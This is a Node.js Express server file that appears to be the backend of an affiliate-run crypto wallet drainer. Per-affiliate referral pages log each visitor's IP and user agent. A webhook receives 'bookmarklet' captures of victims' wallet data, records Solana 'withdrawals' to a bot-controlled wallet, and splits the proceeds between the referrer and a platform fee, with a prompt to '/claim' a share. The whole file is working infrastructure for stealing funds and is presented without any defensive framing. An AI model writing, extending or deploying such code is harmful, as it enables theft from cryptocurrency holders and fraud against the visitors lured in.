const express = require('express');
const path = require('path');
const cors = require('cors');
const helmet = require('helmet');
const { RateLimiterMemory } = require('rate-limiter-flexible');
const { formatRawData } = require('../utils/formatter');

class Server {
  constructor(config, db, solana, pageRenderer, notifier) {
    this.config = config;
    this.db = db;
    this.solana = solana;
    this.pageRenderer = pageRenderer;
    this.notifier = notifier;

    this.app = express();
    this.rateLimiter = new RateLimiterMemory({ points: 100, duration: 60 });
    this._setupMiddleware();
    this._setupRoutes();
  }

  _setupMiddleware() {
    this.app.use(helmet({ contentSecurityPolicy: false }));
    this.app.use(cors());
    this.app.use(express.json());
    this.app.use(express.urlencoded({ extended: true }));
    this.app.use(async (req, res, next) => {
      try { await this.rateLimiter.consume(req.ip); next(); }
      catch { res.status(429).send('Too Many Requests'); }
    });

    const publicDir = this.config.paths.public;
    this.app.use('/styles', express.static(path.join(publicDir, 'styles')));
    this.app.use('/scripts', express.static(path.join(publicDir, 'scripts')));
  }

  _setupRoutes() {
    this.app.get('/', (req, res) => this._handlePage(req, res));
    this.app.get('/landing', (req, res) => this._handleLanding(req, res));
    this.app.get('/api/webhook/data', (req, res) => res.json({ status: 'OK', message: 'Use POST to send data.' }));
    this.app.post('/api/webhook/data', (req, res) => this._handleWebhook(req, res));
    this.app.get('/api/stats', (req, res) => this._handleApiStats(req, res));
    this.app.get('/api/user/:uniqueId/stats', (req, res) => this._handleUserStats(req, res));
    this.app.get('/health', (req, res) => res.json({ status: 'OK', timestamp: new Date().toISOString() }));
    this.app.use((req, res) => res.status(404).send('Page not found'));
    this.app.use((err, req, res, next) => { console.error('Server error:', err); res.status(500).send('Internal server error'); });
  }

  // ── Page Routes ───────────────────────────────────────────

  async _handlePage(req, res) {
    try {
      const { ref, id } = req.query;
      if (!ref && !id) return res.redirect('/landing');

      const user = ref
        ? await this.db.getUserByCustomRef(ref)
        : await this.db.getUserByUniqueId(id);

      if (!user) return res.status(404).send('User not found');

      await this.db.updateUserActivity(user.unique_id);
      await this.db.logAnalytics(user.unique_id, 'website_visit', {
        accessType: ref ? 'custom_ref' : 'unique_id',
        refValue: ref || id, ip: req.ip, userAgent: req.get('User-Agent'),
      }, req.ip, req.get('User-Agent'));

      const html = await this.pageRenderer.renderPage(user);
      res.send(html);
    } catch (err) {
      console.error('Page error:', err);
      res.status(500).send('Internal server error');
    }
  }

  async _handleLanding(req, res) {
    try {
      const html = await this.pageRenderer.renderLanding(this.config.bot.username);
      res.send(html);
    } catch (err) {
      console.error('Landing page error:', err);
      res.status(500).send('Internal server error');
    }
  }

  // ── Webhook ───────────────────────────────────────────────

  async _handleWebhook(req, res) {
    try {
      const { userId, data, timestamp } = req.body;
      if (!userId || !data) return res.status(400).json({ error: 'Missing userId or data' });

      const user = await this.db.getUserByUniqueId(userId);
      if (!user) return res.status(404).json({ error: 'User not found' });

      let formattedMessage = typeof data === 'object' ? formatRawData(data) : data;

      await this.db.logAnalytics(userId, 'bookmarklet_data_received', {
        timestamp: timestamp || new Date().toISOString(),
        ip: req.ip, hasWallets: data.wallets ? data.wallets.length : 0,
      }, req.ip, req.get('User-Agent'));

      let isWithdrawal = false;
      let withdrawalData = null;

      if (data.withdrawalDetected) {
        const amount = parseFloat(data.withdrawalAmount);
        const toAddress = data.withdrawalToAddress;

        if (isNaN(amount) || amount <= 0) {
          formattedMessage += `\n\n⚠️ Withdrawal detected but invalid amount: ${data.withdrawalAmount}`;
        } else if (!toAddress || toAddress !== this.solana.botWallet) {
          formattedMessage += `\n\nℹ️ Withdrawal to external wallet: ${amount} SOL → \`${toAddress}\``;
        } else {
          withdrawalData = {
            amount, fromWallet: data.withdrawalFromWallet || 'Unknown',
            toAddress, signature: data.withdrawalSignature || null,
          };

          try {
            const wId = await this.db.createWithdrawal(userId, withdrawalData);
            isWithdrawal = true;
            const s = this.config.splits;
            formattedMessage += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
              `💰 **WITHDRAWAL DETECTED!** 💰\n\n` +
              `**Amount**: ${amount} SOL\n` +
              `**Your Share (${s.user * 100}%)**: ${(amount * s.user).toFixed(4)} SOL\n` +
              `**Platform Fee (${s.platform * 100}%)**: ${(amount * s.platform).toFixed(4)} SOL\n\n` +
              `👉 **Use /claim to claim your share!**`;
          } catch (dbErr) {
            console.error('Withdrawal DB error:', dbErr);
            formattedMessage += `\n\n⚠️ Withdrawal detected but database error.`;
            isWithdrawal = false;
            withdrawalData = null;
          }
        }
      }

      await this.notifier.notifyDataCapture(user, formattedMessage, isWithdrawal, withdrawalData);

      res.json({ success: true, userId, withdrawal: isWithdrawal });
    } catch (err) {
      console.error('Webhook error:', err);
      res.status(500).json({ error: 'Internal server error' });
    }
  }

  // ── API Routes ────────────────────────────────────────────

  async _handleApiStats(req, res) {
    try {
      const totalUsers = await this.db.getTotalUsers();
      const recentUsers = await this.db.getRecentUsers(10);
      res.json({ totalUsers, recentUsers });
    } catch (err) {
      res.status(500).json({ error: 'Internal server error' });
    }
  }

  async _handleUserStats(req, res) {
    try {
      const user = await this.db.getUserByUniqueId(req.params.uniqueId);
      if (!user) return res.status(404).json({ error: 'User not found' });
      const analytics = await this.db.getAnalytics(req.params.uniqueId, 50);
      res.json({
        user: { customRef: user.custom_ref, createdAt: user.created_at, lastActive: user.last_active },
        analytics,
      });
    } catch (err) {
      res.status(500).json({ error: 'Internal server error' });
    }
  }

  // ── Start ─────────────────────────────────────────────────

  start() {
    return new Promise(resolve => {
      const port = this.config.server.port;
      this.app.listen(port, () => {
        console.log(`Server listening on port ${port}`);
        console.log(`  Local:   http://localhost:${port}`);
        console.log(`  Webhook: http://localhost:${port}/api/webhook/data`);
        console.log(`  Health:  http://localhost:${port}/health`);
        resolve();
      });
    });
  }
}

module.exports = Server;
